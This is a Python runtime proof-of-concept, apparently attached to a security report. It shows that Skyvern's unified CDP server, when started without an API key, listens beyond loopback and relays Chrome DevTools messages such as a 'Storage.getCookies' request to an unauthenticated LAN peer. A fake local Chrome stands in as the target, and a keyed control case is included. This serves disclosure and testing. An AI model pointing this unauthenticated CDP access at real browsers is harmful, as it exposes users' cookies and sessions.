#!/usr/bin/env python3
"""SKY-CDP-01 runtime proof.

Runs the *real* `skyvern/cli/core/unified_server.py` module, unmodified, with a
stand-in Chrome CDP endpoint, then talks to it the way a LAN attacker would.

What this shows:
  1. the listening socket is not loopback-only,
  2. /json/list answers with no x-api-key and returns a usable ws URL,
  3. /devtools/... upgrades and relays CDP messages with no credential,
  4. control: the same requests get 401 when the server was built with a key.

Usage: repro_bind_auth.py /path/to/skyvern
Needs: aiohttp, httpx, structlog (the module's only third-party imports).
"""

from __future__ import annotations

import asyncio
import importlib.util
import json
import pathlib
import socket
import sys

import aiohttp
from aiohttp import web

LIST_PORT = 19222
CHROME_PORT = 19223
KEYED_PORT = 19224
CHROME_KEYED_PORT = 19225
PAGE_ID = "SKY-CDP-01-PAGE"


def lan_ip() -> str:
    """The address a peer would use. No packet is sent."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("192.0.2.1", 9))
        return s.getsockname()[0]
    finally:
        s.close()


def load_unified_server(src: pathlib.Path):
    path = src / "skyvern/cli/core/unified_server.py"
    if not path.is_file():
        raise SystemExit(f"missing {path}")
    spec = importlib.util.spec_from_file_location("skyvern_unified_server_under_test", path)
    module = importlib.util.module_from_spec(spec)
    assert spec.loader is not None
    # dataclasses resolve the defining module through sys.modules, so register it first.
    sys.modules[spec.name] = module
    spec.loader.exec_module(module)
    return module


async def fake_chrome(port: int) -> tuple[web.AppRunner, asyncio.Task]:
    app = web.Application()

    async def version(_: web.Request) -> web.Response:
        return web.json_response({"Browser": "Chrome/999.0 fake", "webSocketDebuggerUrl": f"ws://127.0.0.1:{port}/devtools/browser/FAKE"})

    async def listing(request: web.Request) -> web.Response:
        host = request.headers.get("Host", f"127.0.0.1:{port}")
        return web.json_response(
            [
                {
                    "id": PAGE_ID,
                    "type": "page",
                    "url": "https://mail.example/",
                    "webSocketDebuggerUrl": f"ws://127.0.0.1:{port}/devtools/page/{PAGE_ID}",
                    "devtoolsFrontendUrl": f"http://{host}/devtools/frontend/{PAGE_ID}",
                }
            ]
        )

    async def ws(request: web.Request) -> web.WebSocketResponse:
        sock = web.WebSocketResponse()
        await sock.prepare(request)
        async for msg in sock:
            if msg.type == aiohttp.WSMsgType.TEXT:
                await sock.send_str(msg.data)  # echo, standing in for Chrome
        return sock

    app.router.add_get("/json", listing)
    app.router.add_get("/json/list", listing)
    app.router.add_get("/json/version", version)
    app.router.add_get("/devtools/{path:.*}", ws)

    runner = web.AppRunner(app)
    await runner.setup()
    await web.TCPSite(runner, "127.0.0.1", port).start()
    return runner, asyncio.create_task(asyncio.sleep(3600))


async def main(src: pathlib.Path) -> int:
    unified = load_unified_server(src)
    ip = lan_ip()
    failures = 0
    print(f"LAN address used as the attacker: {ip}")

    runners = []
    try:
        chrome_a, task_a = await fake_chrome(CHROME_PORT)
        runners.append(chrome_a)
        chrome_b, task_b = await fake_chrome(CHROME_KEYED_PORT)
        runners.append(chrome_b)

        plain = unified.UnifiedServer(
            unified.UnifiedServerConfig(port=LIST_PORT, chrome_cdp_port=CHROME_PORT, api_key=None)
        )
        await plain.start()
        print(f"started real UnifiedServer on port {LIST_PORT} with api_key=None")

        # 1. reachable on the LAN address, so the socket is not loopback-only
        try:
            reader, writer = await asyncio.open_connection(ip, LIST_PORT)
            writer.close()
            await writer.wait_closed()
            print(f"PASS 1: TCP connect to {ip}:{LIST_PORT} succeeded (socket is not loopback-only)")
        except Exception as e:  # noqa: BLE001
            print(f"FAIL 1: cannot reach {ip}:{LIST_PORT}: {e}")
            failures += 1

        # 2. /json/list with no key
        async with aiohttp.ClientSession() as session:
            async with session.get(f"http://{ip}:{LIST_PORT}/json/list") as r:
                body = await r.json(content_type=None)
                if r.status == 200 and isinstance(body, list) and body:
                    print(f"PASS 2: GET /json/list -> 200 with no x-api-key, {len(body)} target(s)")
                    ws_url = body[0].get("webSocketDebuggerUrl", "")
                    print(f"        attacker gets: {ws_url}")
                else:
                    print(f"FAIL 2: GET /json/list -> {r.status} {body!r}")
                    failures += 1
                    ws_url = ""

            # 3. WebSocket upgrade and message relay with no credential
            if ws_url:
                try:
                    async with session.ws_connect(ws_url, timeout=5) as ws:
                        await ws.send_str(json.dumps({"id": 1, "method": "Storage.getCookies"}))
                        reply = await asyncio.wait_for(ws.receive(), timeout=5)
                        if reply.type == aiohttp.WSMsgType.TEXT and "Storage.getCookies" in reply.data:
                            print("PASS 3: /devtools WebSocket upgraded and relayed the CDP message, no auth")
                        else:
                            print(f"FAIL 3: unexpected reply {reply!r}")
                            failures += 1
                except Exception as e:  # noqa: BLE001
                    print(f"FAIL 3: WebSocket failed: {e}")
                    failures += 1
            else:
                print("FAIL 3: no webSocketDebuggerUrl to test")
                failures += 1

        # 4. control: same server code, with a key, refuses
        keyed = unified.UnifiedServer(
            unified.UnifiedServerConfig(port=KEYED_PORT, chrome_cdp_port=CHROME_KEYED_PORT, api_key="s3cret")
        )
        await keyed.start()
        async with aiohttp.ClientSession() as session:
            async with session.get(f"http://{ip}:{KEYED_PORT}/json/list") as r:
                if r.status == 401:
                    print("PASS 4: control — with api_key set, the same request gets 401")
                else:
                    print(f"FAIL 4: control request returned {r.status}, expected 401")
                    failures += 1
            async with session.get(
                f"http://{ip}:{KEYED_PORT}/json/list", headers={"x-api-key": "s3cret"}
            ) as r2:
                print(f"        (with the key: {r2.status})")
        await keyed.stop()
        await plain.stop()

    finally:
        for runner in runners:
            await runner.cleanup()

    print(f"RESULT: {failures} failure(s)")
    if failures == 0:
        print("RUNTIME PROOF: the real module serves CDP on the LAN with no credential")
        return 0
    return 1


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(__doc__.strip())
        raise SystemExit(2)
    raise SystemExit(asyncio.run(main(pathlib.Path(sys.argv[1]))))
